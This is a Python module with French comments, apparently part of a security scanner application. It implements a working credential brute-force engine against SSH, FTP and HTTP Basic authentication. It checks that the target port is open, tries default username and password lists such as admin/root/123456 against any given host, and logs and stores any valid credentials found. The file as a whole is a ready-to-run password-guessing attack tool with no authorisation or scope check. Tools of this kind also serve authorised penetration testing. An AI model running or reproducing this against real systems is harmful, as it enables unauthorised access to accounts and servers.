"""
Moteur de bruteforce réseau réel.
Supporte SSH (paramiko) et FTP (ftplib) dans des threads asyncio.
"""

import asyncio
import socket
from datetime import datetime, timezone
from typing import Any
from uuid import uuid4


async def _check_port(host: str, port: int, timeout: float = 3.0) -> bool:
    """Vérifie si un port est ouvert."""
    try:
        _, writer = await asyncio.wait_for(
            asyncio.open_connection(host, port), timeout=timeout
        )
        writer.close()
        await writer.wait_closed()
        return True
    except Exception:
        return False


async def _try_ssh_bruteforce(
    host: str, port: int, username: str, password: str, timeout: float = 5.0
) -> dict[str, Any]:
    """
    Tente une connexion SSH réelle avec paramiko dans un thread séparé.
    """
    def _attempt() -> dict[str, Any]:
        import paramiko
        client = paramiko.SSHClient()
        client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
        try:
            client.connect(
                hostname=host,
                port=port,
                username=username,
                password=password,
                timeout=timeout,
                look_for_keys=False,
                allow_agent=False,
            )
            client.close()
            return {"success": True, "banner": f"SSH {host}:{port}"}
        except paramiko.AuthenticationException:
            return {"success": False, "error": "auth_failed"}
        except (socket.timeout, ConnectionRefusedError, OSError) as e:
            return {"success": False, "error": str(e)}
        except Exception as e:
            return {"success": False, "error": str(e)}

    return await asyncio.to_thread(_attempt)


async def _try_ftp_bruteforce(
    host: str, port: int, username: str, password: str, timeout: float = 5.0
) -> dict[str, Any]:
    """
    Tente une connexion FTP réelle avec ftplib.
    """
    def _attempt() -> dict[str, Any]:
        import ftplib
        try:
            ftp = ftplib.FTP()
            ftp.connect(host, port, timeout=timeout)
            ftp.login(username, password)
            banner = ftp.welcome or f"FTP {host}:{port}"
            ftp.quit()
            return {"success": True, "banner": banner}
        except ftplib.error_perm:
            return {"success": False, "error": "auth_failed"}
        except (socket.timeout, ConnectionRefusedError, OSError) as e:
            return {"success": False, "error": str(e)}
        except Exception as e:
            return {"success": False, "error": str(e)}

    return await asyncio.to_thread(_attempt)


async def _try_http_bruteforce(
    host: str, port: int, username: str, password: str, timeout: float = 5.0
) -> dict[str, Any]:
    """
    Tente une authentification HTTP Basic.
    """
    import httpx
    try:
        scheme = "https" if port == 443 else "http"
        url = f"{scheme}://{host}:{port}/"
        async with httpx.AsyncClient(timeout=timeout, verify=False) as client:
            resp = await client.get(url, auth=(username, password))
            if resp.status_code == 200:
                return {"success": True, "banner": f"HTTP {host}:{port} — {resp.status_code}"}
            elif resp.status_code == 401:
                return {"success": False, "error": "auth_failed"}
            else:
                return {"success": False, "error": f"http_{resp.status_code}"}
    except Exception as e:
        return {"success": False, "error": str(e)}


SERVICE_HANDLERS = {
    "SSH": _try_ssh_bruteforce,
    "FTP": _try_ftp_bruteforce,
    "HTTP": _try_http_bruteforce,
    "HTTPS": _try_http_bruteforce,
}


DEFAULT_PORTS = {
    "SSH": 22,
    "FTP": 21,
    "HTTP": 80,
    "HTTPS": 443,
}


async def run_bruteforce(
    host: str,
    service: str = "SSH",
    port: int | None = None,
    usernames: list[str] | None = None,
    passwords: list[str] | None = None,
    delay_ms: int = 500,
    max_attempts: int = 100,
) -> dict[str, Any]:
    """
    Exécute un bruteforce réel sur le service spécifié.
    
    Args:
        host: Adresse IP ou hostname de la cible
        service: Type de service (SSH, FTP, HTTP, HTTPS)
        port: Port du service (auto-détecté si None)
        usernames: Liste d'utilisateurs à tester
        passwords: Liste de mots de passe à tester
        delay_ms: Délai entre chaque tentative (ms)
        max_attempts: Nombre maximum de tentatives
    
    Returns:
        Résultat structuré du bruteforce
    """
    scan_id = str(uuid4())
    started_at = datetime.now(timezone.utc).isoformat()

    if usernames is None:
        usernames = ["admin", "root", "user", "test", "guest", "administrator"]
    if passwords is None:
        passwords = ["admin", "password", "123456", "root", "admin123", "Password123", "letmein", "welcome"]

    port = port or DEFAULT_PORTS.get(service.upper(), 22)

    # Vérifier que le port est ouvert
    is_open = await _check_port(host, port)
    if not is_open:
        return {
            "scan_id": scan_id,
            "host": host,
            "service": service,
            "port": port,
            "status": "error",
            "error": f"Port {port} fermé ou inaccessible",
            "started_at": started_at,
            "completed_at": datetime.now(timezone.utc).isoformat(),
            "duration_seconds": 0,
            "attempts": 0,
            "success": False,
            "credentials": None,
            "logs": [f"[ERR] Port {port} fermé sur {host}"],
        }

    handler = SERVICE_HANDLERS.get(service.upper())
    if not handler:
        return {
            "scan_id": scan_id,
            "host": host,
            "service": service,
            "port": port,
            "status": "error",
            "error": f"Service non supporté: {service}",
            "started_at": started_at,
            "completed_at": datetime.now(timezone.utc).isoformat(),
            "duration_seconds": 0,
            "attempts": 0,
            "success": False,
            "credentials": None,
            "logs": [f"[ERR] Service non supporté: {service}"],
        }

    logs = [f"[OK] Port {port} ouvert sur {host}, début du bruteforce {service}..."]
    logs.append(f"[INFO] {len(usernames)} utilisateurs × {len(passwords)} mots de passe = {len(usernames) * len(passwords)} tentatives")

    attempt = 0
    found_credentials = None
    total_attempts = min(len(usernames) * len(passwords), max_attempts)

    for u_idx, username in enumerate(usernames):
        if found_credentials:
            break
        for p_idx, password in enumerate(passwords):
            if attempt >= max_attempts:
                break

            result = await handler(host, port, username, password)
            attempt += 1

            if result.get("success"):
                found_credentials = {"user": username, "pass": password}
                logs.append(f"[ALERTE] Accès trouvé! {username}:{password}")
                break
            elif attempt <= 10 or attempt % 10 == 0:
                logs.append(f"  [{attempt}/{total_attempts}] {username}:{password} → refusé")

            if delay_ms > 0:
                await asyncio.sleep(delay_ms / 1000)

    completed_at = datetime.now(timezone.utc).isoformat()
    duration = (datetime.fromisoformat(completed_at) - datetime.fromisoformat(started_at)).total_seconds()

    if found_credentials:
        logs.append(f"[SUCCÈS] Identifiants valides: {found_credentials['user']} / {found_credentials['pass']}")
    else:
        logs.append(f"[FIN] Aucun accès trouvé après {attempt} tentatives.")

    result = {
        "scan_id": scan_id,
        "host": host,
        "service": service,
        "port": port,
        "status": "completed",
        "started_at": started_at,
        "completed_at": completed_at,
        "duration_seconds": duration,
        "attempts": attempt,
        "total_possible": total_attempts,
        "success": found_credentials is not None,
        "credentials": found_credentials,
        "logs": logs,
    }

    # Stocker pour consultation ultérieure
    try:
        from app.scanners.scan_manager import ScanStore
        ScanStore.set(scan_id, result)
    except Exception:
        pass

    return result
